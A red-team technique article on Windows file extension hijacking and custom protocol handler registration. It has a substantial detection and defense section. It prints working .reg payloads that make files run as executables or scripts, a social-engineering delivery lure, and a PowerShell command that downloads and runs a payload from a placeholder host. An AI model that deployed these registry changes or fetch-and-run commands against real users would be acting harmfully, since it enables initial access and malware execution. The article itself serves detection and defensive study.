---
title: "The Registry Decides — File Association and Protocol Handler Abuse on Windows"
description: "Windows delegates the decision of what to run when you double-click a file or a link to the registry. The registry has a user-writable section. This article covers the two primitives that abuse that delegation — file association hijacking and protocol handler registration — and why controls that assume an executable extension do not stop them."
date: 2026-11-29
type: "Technique · Initial Access"
category: "Red Team"
difficulty: "Intermediate"
readingTime: 16
tags: [windows, registry, file-association, protocol-handler, initial-access, defense-evasion, detection, mitre-t1546]
draft: false
---

## The premise

When a user double-clicks a document, Windows does not look at the file. It looks at the extension, and then looks up which executable is registered to handle that extension. When a user clicks a link with a custom scheme, Windows does not look at the link target. It looks at the scheme, and then looks up which executable is registered to handle that scheme. In both cases, the operating system is delegating a decision — what code runs — to a lookup table.

That lookup table is the Windows Registry. It has two halves relevant to this decision: `HKEY_LOCAL_MACHINE\Software\Classes`, which is machine-wide and writable only by an administrator, and `HKEY_CURRENT_USER\Software\Classes`, which is per-user and writable by the user's own token. When both halves define the same entry, the user half wins. That precedence is not a bug; it is how the registry is designed, so that a user can override a machine-wide default without needing administrative rights.

An attacker who lands on a user's desktop with any code execution — a malicious `.reg` file, a script inside a macro, a payload dropped by a loader — inherits the ability to write to `HKCU\Software\Classes`. From there, two primitives follow. The first changes or invents a file extension so that a non-executable-looking file is treated as an executable. The second registers a protocol handler so that a click on a custom scheme runs an arbitrary command.

Both primitives are old. File association hijacking has been documented since at least the Windows 95 era; the `.zip`-to-`exefile` trick specifically has appeared in public writeups for years, and MITRE catalogs the class under T1546.001. Protocol handler registration as a delivery mechanism is less frequently discussed but is the same trust decision applied to a different lookup. This article covers both, then explains why the controls that stop a `.exe` in an email attachment do not stop a `.reg` that redefines what a `.zip` is.

## Part One — File extensions are labels, not guarantees

### What the registry actually stores

The registry does not store a mapping from extension to executable directly. It stores a mapping from extension to a **ProgID**, and a separate mapping from ProgID to the executable command and the content type. That indirection is what makes the primitive flexible: the attacker can change the ProgID that an extension points to, or define a new ProgID and a new extension at the same time.

The keys under `HKCU\Software\Classes` look like this:

```
HKCU\Software\Classes\.zip
  (Default)          = "CompressedFolder"      ; ProgID
  Content Type       = "application/x-zip-compressed"

HKCU\Software\Classes\CompressedFolder
  ...
```

The shell reads `.zip`, resolves it to `CompressedFolder`, and then resolves `CompressedFolder` to whatever executable and arguments are registered. Changing the `(Default)` value of `.zip` to point at a ProgID that resolves to `exefile` makes every `.zip` behave as an executable. That is the whole primitive.

### Hijacking an existing extension

The simplest version is the `.zip` → `exefile` change. The `.reg` file below writes a new `Content Type` and ProgID for `.zip` under `HKCU`:

```
Windows Registry Editor Version 5.00

[HKEY_CURRENT_USER\Software\Classes\.zip]
@="exefile"
"Content Type"="x-msdownload"
```

After the user runs that `.reg`, double-clicking any `.zip` in their profile executes it as if it were an `.exe`. The shell does not prompt beyond the standard "Open File — Security Warning" dialog that Windows shows for executable content, and the user who expected a ZIP has no reason to read the prompt carefully.

The delivery pattern is as unremarkable as it is effective: a ZIP containing the `.reg` and a second file whose `.exe` extension was renamed to `.zip`. The user is told (in the accompanying email, or in a text file inside the ZIP) that they need to run the `.reg` to "enable the extraction" or "decrypt the archive." They run it. They then double-click the second file, expecting a folder to open. The second file runs.

The `.zip` extension works well because ZIP attachments are common, less scrutinized by email gateways than executables, and rarely blocked by policy. The same trick works with `.pdf`, `.docx`, `.png`, or any extension the organization routinely receives, subject to one caveat.

### The caveat — existing extensions may need cleanup

Windows does not consult only `HKCU\Software\Classes\.zip`. It also consults `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\FileExts\.zip`, which stores per-user override preferences. If a value exists under that key, it may take precedence over the `Software\Classes` entry, and the hijack silently fails.

The fix, from the attacker's perspective, is to add a `Delete` directive in the `.reg` file, or to use an extension that has no existing override. Both are common in public writeups and in the notes that follow this article's style.

### Custom extensions avoid the conflict entirely

The cleaner version of the primitive does not touch any existing extension. It defines a new one that no legitimate software uses, so there is no override to fight and no "why is this file now behaving as an executable" signal for the user. The attacker picks a name that sounds like a document (`.dispatch`, `.filing`, `.brief`), writes the `.reg`, and then delivers a file with that extension alongside it.

```
Windows Registry Editor Version 5.00

[HKEY_CURRENT_USER\Software\Classes\.dispatch]
@="exefile"
"Content Type"="x-msdownload"
```

Now any file named `Q4-Report.dispatch` runs as an executable. The extension has no default icon, no association with any installed software, and — before the `.reg` runs — does nothing at all when double-clicked. After the `.reg` runs, it does exactly what the attacker's ProgID says.

The "what it does" does not have to be an executable. It can be a script. The `.reg` below maps a custom extension to `VBSFile`, which makes the file execute through `wscript.exe` instead of through the PE loader:

```
Windows Registry Editor Version 5.00

[HKEY_CURRENT_USER\Software\Classes\.dispatch]
@="VBSFile"
```

That change matters for evasion. Many endpoint products and mail gateways flag an unsigned `.exe` even when it is renamed; almost none flag `wscript.exe` as suspicious by itself, because it is a legitimate Windows binary. The detection has to come from the parent-child relationship (a `.reg` write followed by `wscript.exe` spawning from a browser or mail client), not from the file name or extension.

### Why it works at the delivery layer

The primitive bypasses three layers of control simultaneously:

- **Email gateways** filter by extension allowlist or blocklist. A `.zip` containing a `.reg` and a `.dispatch` file passes most of them, because neither is an executable extension. The `.reg` is a text file; the `.dispatch` is an unknown extension.
- **Mark-of-the-Web** is applied to the container (the ZIP), not to the contents after extraction in a way that blocks the `.reg`. Windows will prompt before merging the `.reg`, but the prompt is the same "are you sure?" dialog that a legitimate installer triggers, so the user has no signal to distinguish them.
- **User training** teaches users not to open unexpected `.exe` files. It does not teach them to refuse a `.reg` that a document claims is required. The `.reg` is presented as a prerequisite, not as the payload.

The result is a delivery path that survives the controls an organization is most likely to have deployed, because each control makes a different assumption about what "dangerous" looks like.

## Part Two — Protocol handlers are requests, not contracts

### User scope, machine scope, and precedence

A protocol handler is the registry entry that tells Windows which application handles a given URL scheme. `http://`, `https://`, `mailto:`, `ms-settings:` — every one of them corresponds to a key under `Software\Classes`. There are two registration points:

- `HKEY_LOCAL_MACHINE\Software\Classes\<scheme>` — machine-wide, requires administrator rights.
- `HKEY_CURRENT_USER\Software\Classes\<scheme>` — per-user, requires only the user's token.

If a scheme is registered in both, the user-scope entry takes precedence. That is the same precedence rule as file extensions, applied to a different lookup. It means the attacker does not need administrative rights to register a new protocol handler, and does not need to modify any existing handler — the new scheme is simply a key that did not previously exist.

### The minimum viable handler

A protocol handler needs three things under `HKCU\Software\Classes\<scheme>`:

- The `(Default)` value, which holds a human-readable description (e.g., "URL: Secure Document Protocol").
- A string value named `URL Protocol` (the value itself is empty; its presence is what marks the key as a protocol handler).
- A subkey tree `shell\open\command` whose `(Default)` value is the command to run.

The command receives the clicked URL as `%1` (or, in some configurations, as an additional argument), which lets the attacker pass parameters, tokens, or file paths through the scheme. In its simplest form, the command is a fixed string:

```
Windows Registry Editor Version 5.00

[HKEY_CURRENT_USER\Software\Classes\contoso]
@="URL:Contoso Document Viewer"
"URL Protocol"=""

[HKEY_CURRENT_USER\Software\Classes\contoso\shell]

[HKEY_CURRENT_USER\Software\Classes\contoso\shell\open]

[HKEY_CURRENT_USER\Software\Classes\contoso\shell\open\command]
@="wscript.exe //B C:\\Users\\Public\\viewer.vbs"
```

After the `.reg` runs, navigating to `contoso://anything` in any browser — or clicking a link with that scheme in a Word document, a PDF, or an email — launches `wscript.exe` with the specified script. The URL after the scheme is discarded if the command does not reference `%1`; if the command does reference `%1`, the attacker can pass additional paths or arguments through the link.

The command does not need to point at a file on disk. It can download and execute:

```
@="powershell.exe -NoP -W Hidden -Command \"iwr -uri https://<host>/payload.exe -outfile $env:TEMP\\p.exe; Start-Process $env:TEMP\\p.exe\""
```

That form is louder than the static one, and any endpoint product that inspects `powershell.exe` command lines will flag it. The quieter variant uses a LOLBin that already exists on the system, or a script already present in the user's profile, so the process tree looks more like normal activity.

### What the user sees

The browser asks the user to confirm opening the external application. That prompt is the only user-facing signal, and it is the same prompt that legitimate schemes (`teams:`, `zoommtg:`, `slack:`) trigger every day. A user who has clicked a `teams:` link before has been trained, by their own productivity tools, to click "Open" on this exact dialog. The prompt is not a security control; it is a confirmation.

Once the user clicks "Open," the command runs with the user's privileges. There is no elevation prompt, no UAC, and no additional warning. The protocol handler is registered, and the shell trusts it, exactly as it trusts the built-in handlers.

### Why it works at the delivery layer

Protocol handlers bypass a different set of controls than file extensions, because the threat model is different:

- **Email gateways** see a `.docx` (or a `.pdf`, or an `.html` page) that contains a link. Links are not blocked. The `.reg` is a separate attachment; some gateways strip `.reg` by default, but the technique can also be delivered by hosting the `.reg` on an attacker-controlled site and having the user download it as part of a "viewer installation" step.
- **Browser security** treats the external protocol handoff as a user-authorized action. There is no sandbox escape, no exploit, and no vulnerability: the user explicitly approved the handoff.
- **Application allowlisting** (WDAC, AppLocker) is enforced per executable, not per protocol. If `wscript.exe` or `powershell.exe` or the LOLBin of choice is allowed by policy, the handler works. The handler itself is not an executable; it is a registry key.

The primitive is therefore most useful when the payload runs through a binary that the environment has already allowed. That is not a bug in the allowlist; it is a consequence of the allowlist being about binaries rather than about the chain of decisions that led to a binary running.

## Part Three — The decision the shell makes, and why it is hard to intercept

The two primitives are not separate techniques. They are the same technique applied to two different lookups that the shell performs. When the user interacts with a file, the shell resolves an extension to a ProgID to a command. When the user interacts with a link, the shell resolves a scheme to a command. In both cases:

1. The lookup is user-writable.
2. The precedence rule favors the user's key over the machine's key.
3. The prompt the user sees is a confirmation, not an authorization check.
4. The command runs with the user's privileges, not the attacker's.
5. The control that would stop the resulting binary (EDR, AppLocker, WDAC) is applied to the binary, not to the lookup that led to it.

That last point is the source of most of the difficulty. Controls are designed around "what executable is running," and the primitive does not create a new executable. It changes which existing executable runs. A `.dispatch` file that is treated as `wscript.exe` does not produce a new process name; it produces `wscript.exe`, which is in the baseline. A `contoso://` link that launches `powershell.exe` does not produce a new binary; it produces `powershell.exe`, which is also in the baseline. The detection has to come from correlation, not from the binary.

## Detection and Defense

### Detecting the file extension primitive

The registry change is visible in Sysmon Event ID 13 (RegistryEvent: Value Set) under `HKCU\Software\Classes\<extension>` and `HKCU\Software\Classes\<ProgID>`. Event ID 12 (RegistryEvent: Object Create and Delete) captures the new keys. The relevant filter is any modification to `HKCU\Software\Classes` where the extension did not previously exist, or where the ProgID changed from a known handler to `exefile`, `VBSFile`, `JSFile`, or similar.

The difficulty is noise. Legitimate installers write to `HKCU\Software\Classes` regularly: every per-user installation of a browser, a PDF viewer, or a document editor creates or modifies an extension key. The detection cannot be "any write to `Software\Classes`," because that would alert on every software installation.

The signals that reduce noise:

- **A write to `Software\Classes` that follows the creation of a `.reg` file in `Downloads`, `Temp`, or an email attachment cache.** This correlation — a `.reg` file dropped, then a registry write — is the actual behavior of the technique. Legitimate installers do not normally drop a `.reg` for the user to run; they write to `HKCU` directly through their own installer.
- **A `.reg` file being executed by `regedit.exe /s` or by double-click.** Sysmon Event ID 1 (Process Create) captures `regedit.exe` with a script argument, and the parent process (browser, mail client, Explorer) is the relevant context.
- **A process spawn from a file whose extension does not match the process.** If `wscript.exe` is spawned by `explorer.exe` after a `.dispatch` file is double-clicked, Sysmon Event ID 1 records the parent and the command line, which includes the file path. Correlating the child process with the parent's recent file-system activity is the practical detection.
- **A new extension appearing in the user's profile and then being double-clicked.** The sequence "new key under `Software\Classes`" followed by "Explorer-driven process create with that extension in the command line" is much narrower than either event alone.

### Detecting the protocol handler primitive

The registry change is visible in the same Sysmon events, filtered to `HKCU\Software\Classes\<scheme>` with a `URL Protocol` value. The key structure is distinctive: a new scheme that did not previously exist, with a `shell\open\command` subkey.

The harder detection is the execution. The browser's handoff to an external application produces a process tree that looks like:

- `chrome.exe` / `firefox.exe` / `msedge.exe` (or `WINWORD.EXE`, if the link was in a document) spawns the handler binary.
- The handler binary is the `(Default)` value of `shell\open\command`.

Correlation rules that catch the common patterns:

- **`wscript.exe`, `cscript.exe`, or `mshta.exe` spawned by a browser or Office process.** Legitimate web applications do not, in most environments, launch these binaries via a protocol handoff.
- **`powershell.exe` spawned by a browser or Office process with `-Command` and a download primitive in the command line.**
- **Any process spawned by a browser where the command line contains a URL scheme that is not in the baseline of approved schemes.** The baseline is small: `http`, `https`, `mailto`, `tel`, `ms-settings`, `microsoft-edge`, `ms-teams`, and a handful of others per organization.

### Controls that help and controls that do not

**WDAC and AppLocker** enforce by binary, not by extension. A payload renamed to `.zip` and executed through a hijacked `.zip` association is still the same binary. If the binary is unsigned and the policy is in enforce mode, it is blocked — regardless of the `.reg` that made it executable. Where WDAC and AppLocker fail is when the payload is signed by a publisher already on the allowlist, or when the payload runs through a LOLBin (`wscript.exe`, `powershell.exe`) that the policy allows for legitimate use. The primitive does not defeat WDAC; it selects payloads that WDAC already trusts.

**Email gateway attachment filtering** catches the `.reg` if the gateway is configured to strip `.reg` by default. Many are, because `.reg` files have no legitimate business use in inbound mail. The technique adapts by hosting the `.reg` on a website and delivering a link, or by embedding the registry content in an `.iso`, `.img`, or `.vhd` container that the gateway does not inspect. The control that matters is "do not deliver containers that are not required by business," not "block `.reg`."

**User training** helps at the margin. Users who have been trained to refuse a `.reg` presented as a document prerequisite will sometimes refuse it. They will also sometimes run it because the email came from a known sender, or because the `.txt` inside the ZIP explained why it was needed. Training is not a substitute for detection; it is an additional layer.

**Controlled Folder Access, ASR rules, and similar behavioral controls** do not target this primitive directly. The relevant ASR rule — "Block executable content from email client and webmail" — catches a payload dropped directly from an email, not a `.reg` that changes a lookup table. The behavior is not "execute a downloaded file"; it is "write a registry key, then execute a file that was already on disk under a different name."

### The control that actually reduces the risk

The single control with the most leverage is **monitoring the lookup table itself, not just the binaries it launches.** A SIEM rule that alerts on any write to `HKCU\Software\Classes\<extension>` where the extension is not in the baseline of installed software, combined with a rule that alerts on any new `URL Protocol` value under `HKCU\Software\Classes`, produces a much narrower signal than process-level monitoring. The technique requires the registry write; the registry write is observable; the registry write is not part of normal user activity except during software installation, and software installation is itself observable.

That is the asymmetry the defender can exploit. The attacker needs the write to survive long enough for the user to click; the defender needs the write to be visible at all. The write is visible. The question is whether the organization is watching the right key.

## Key Takeaways

**1. The registry is the decision point, not the file.** Windows does not execute a `.zip`; it resolves `.zip` to a ProgID, and the ProgID to a command. Changing either resolution makes the `.zip` behave as something else. The primitive works because the decision is delegated, and the delegation is user-writable.

**2. Two lookups, one trust decision.** File extensions and protocol handlers are different tables but the same pattern: a user-writable key under `HKCU\Software\Classes` overrides the machine-wide default, and the shell trusts the result. Hardening one without the other leaves the same trust decision exposed.

**3. Controls that key on "executable extension" are the wrong layer.** Email gateways, user training, and file-extension blocklists assume the dangerous file has a dangerous extension. The primitive changes what a safe-looking extension means, so the control no longer corresponds to the threat.

**4. WDAC and AppLocker reduce the payload space but not the primitive.** An unsigned payload renamed to `.dispatch` and launched through a hijacked association is still an unsigned payload, and a policy in enforce mode still blocks it. The primitive selects for payloads the policy already trusts; it does not defeat the policy.

**5. The observability is in the registry write, not the process launch.** Sysmon Event IDs 12 and 13 under `HKCU\Software\Classes` capture the technique at the moment it modifies the lookup table. Correlating that write with the subsequent process launch produces a detection that is narrower than either event alone and survives payload variation.
